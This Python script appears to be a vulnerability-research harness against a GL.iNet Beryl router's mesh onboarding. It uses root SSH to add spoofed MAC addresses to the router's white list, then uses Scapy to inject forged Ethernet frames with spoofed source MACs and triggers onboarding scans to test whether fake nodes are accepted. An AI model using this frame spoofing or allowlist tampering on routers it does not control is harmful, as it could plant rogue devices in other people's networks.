"""Cut #1: feed the direct-candidate gate via GL's own UCI (gl-black_white_list).
[1] add 193/195 factory MACs to the WHITE list, commit, reload the service, verify /proc mesh_node.
[2] if that lands, re-fire byte-exact SEARCH frames + trigger_onbd_scan + capture verdict.
[3] also grab Beryl's exact GL fw version string for the report."""
import os, sys, json, hashlib, time, threading
os.environ.setdefault("ProgramFiles", r"C:\Program Files")
np = r"C:\Program Files\Npcap\W64"
if np not in os.environ.get("PATH",""): os.environ["PATH"] = np + ";" + os.environ.get("PATH","")
sys.path.insert(0, os.getcwd())
from beryl_ssh import BerylSSH
import gl_router as G

b = BerylSSH()
def bsh(cmd, t=45):
    rc, out, err = b.run(cmd, timeout=t)
    return out

print("== [0] Beryl exact GL firmware version ==")
print(bsh("cat /etc/amx/device-info/* 2>/dev/null | head -20; echo '---'; cat /etc/board 2>/dev/null; "
          "opkg show gl-wld 2>/dev/null | grep -aiE 'version' | head -2; cat /etc/glinet/fw_version 2>/dev/null"))

print("== [1] UCI white-list: add beacons ==")
out = bsh("echo 'BEFORE:'; cat /proc/gl-black_white_list/mesh_node; echo; "
          "uci -q set gl-black_white_list.global.mode=black; "
          "i=0; for m in MAC_17 MAC_24; do "
          "  uci -q add_list gl-black_white_list.white=$m; i=$((i+1)); done; "
          "uci commit gl-black_white_list; echo commit_rc=$?; "
          "/etc/init.d/gl-black_white_list restart 2>&1; sleep 2; "
          "echo 'AFTER:'; cat /proc/gl-black_white_list/mesh_node; "
          "echo '--- uci now ---'; uci show gl-black_white_list | grep -aiE 'white|mode' | head")
print(out)

landed = "MAC_17" in out and "MAC_24" in out
print("beacons in mesh_node proc:", landed)

if not landed:
    print("== [1b] alt: the service may rebuild from mesh topology only; try control-file add + resync ==")
    out2 = bsh("echo 'add MAC_17' > /proc/gl-black_white_list/control; "
               "echo 'add MAC_24' > /proc/gl-black_white_list/control; sleep 1; "
               "cat /proc/gl-black_white_list/mesh_node; echo '--- list ---'; cat /proc/gl-black_white_list/list")
    print(out2)
    landed = "MAC_17" in out2

if not landed:
    print("\n[CUT1 NOT LANDED] - aborting wire re-fire; will need Cut #2 (Lua module shadow).")
    b.close(); sys.exit(0)

# fire frames + trigger
print("== [2] re-fire SEARCH frames + trigger scan ==")
f193 = bsh("cat /tmp/_fz_193_se.hex 2>/dev/null").strip() or bsh("cat /tmp/_fr_193.hex 2>/dev/null").strip()
f195 = bsh("cat /tmp/_fz_195_se.hex 2>/dev/null").strip() or bsh("cat /tmp/_fr_195.hex 2>/dev/null").strip()
print("frame bytes:", len(f193)//2, len(f195)//2)
if not f193 or not f195:
    print("frames gone from /tmp (rebooted?) - need rebuild"); b.close(); sys.exit(0)

from scapy.all import conf, Ether, Raw, sendp
IF = next((k for k in conf.ifaces if "3B1A51C4" in k.upper()), None)
F193 = Ether(dst="MAC_03", src="MAC_17", type=0x893a) / Raw(load=bytes.fromhex(f193))
F195 = Ether(dst="MAC_03", src="MAC_24", type=0x893a) / Raw(load=bytes.fromhex(f195))

def rpc_call(m, p=None):
    G.login("root", os.environ.get("GLPW","__GLPW__"))
    ch = G.rpc("challenge", {"username":"root"})["result"]
    cr = G.sha256_crypt(os.environ.get("GLPW","__GLPW__"), ch["salt"])
    sid = G.rpc("login", {"username":"root","hash":hashlib.sha256(
        ("root:%s:%s"%(cr,ch["nonce"])).encode()).hexdigest()})["result"]["sid"]
    r = G.rpc("call",[sid,"mesh",m]+([p] if p is not None else []))
    return r.get("result", r.get("error"))

stop = {"run": True}
sent = {}
def pump(secs):
    end = time.time()+secs
    while stop["run"] and time.time() < end:
        for nm, fr in (("193",F193),("195",F195)):
            try: sendp(fr, iface=IF, loop=0, verbose=False); sent[nm]=sent.get(nm,0)+1
            except Exception: pass
        time.sleep(2.5)

p = threading.Thread(target=pump, args=(30,), daemon=True); p.start()
time.sleep(5)
print("trigger_onbd_scan ->", json.dumps(rpc_call("trigger_onbd_scan", {}))[:100])
last=None
while p.is_alive():
    time.sleep(10)
    st = rpc_call("get_status", {}); st = st.get("status", st) if isinstance(st, dict) else {}
    ws = rpc_call("get_wps_status", {})
    wl = ws.get("wpslist", []) if isinstance(ws, dict) else []
    line = "onbd=%s node_add=%s wps=%s" % (st.get("onbd_scan_status"), st.get("node_add_status"),
          sorted({(e.get("mac") if isinstance(e,dict) else e) for e in wl}))
    if line != last:
        print("%s %s" % (time.strftime("%H:%M:%S"), line)); last = line
stop["run"]=False
p.join(timeout=5)
print("sent:", sent, "| last poll:", last if last else "(none)")

print("== [3] verdict ==")
out = bsh("grep -ahE 'adding agent|add nodes|PRECONFIG-CANDIDATE|agent scan|direct_candidate|blocked|candidat' /var/log/gl-mesh /tmp/log/gl-mesh.0* 2>/dev/null | tail -12; "
          "echo '--- scan finished ---'; grep -ah 'onboarding scan finished' /var/log/gl-mesh /tmp/log/gl-mesh.0* 2>/dev/null | tail -3; "
          "echo '--- wpslist ---'; true")
print(out if out.strip() else "(empty)")
try:
    ws = rpc_call("get_wps_status", {})
    print("wpslist:", json.dumps(ws.get("wpslist", []) if isinstance(ws, dict) else ws)[:500])
except Exception as e:
    print("verdict rpc err", str(e)[:80])
b.close()
print("DONE")


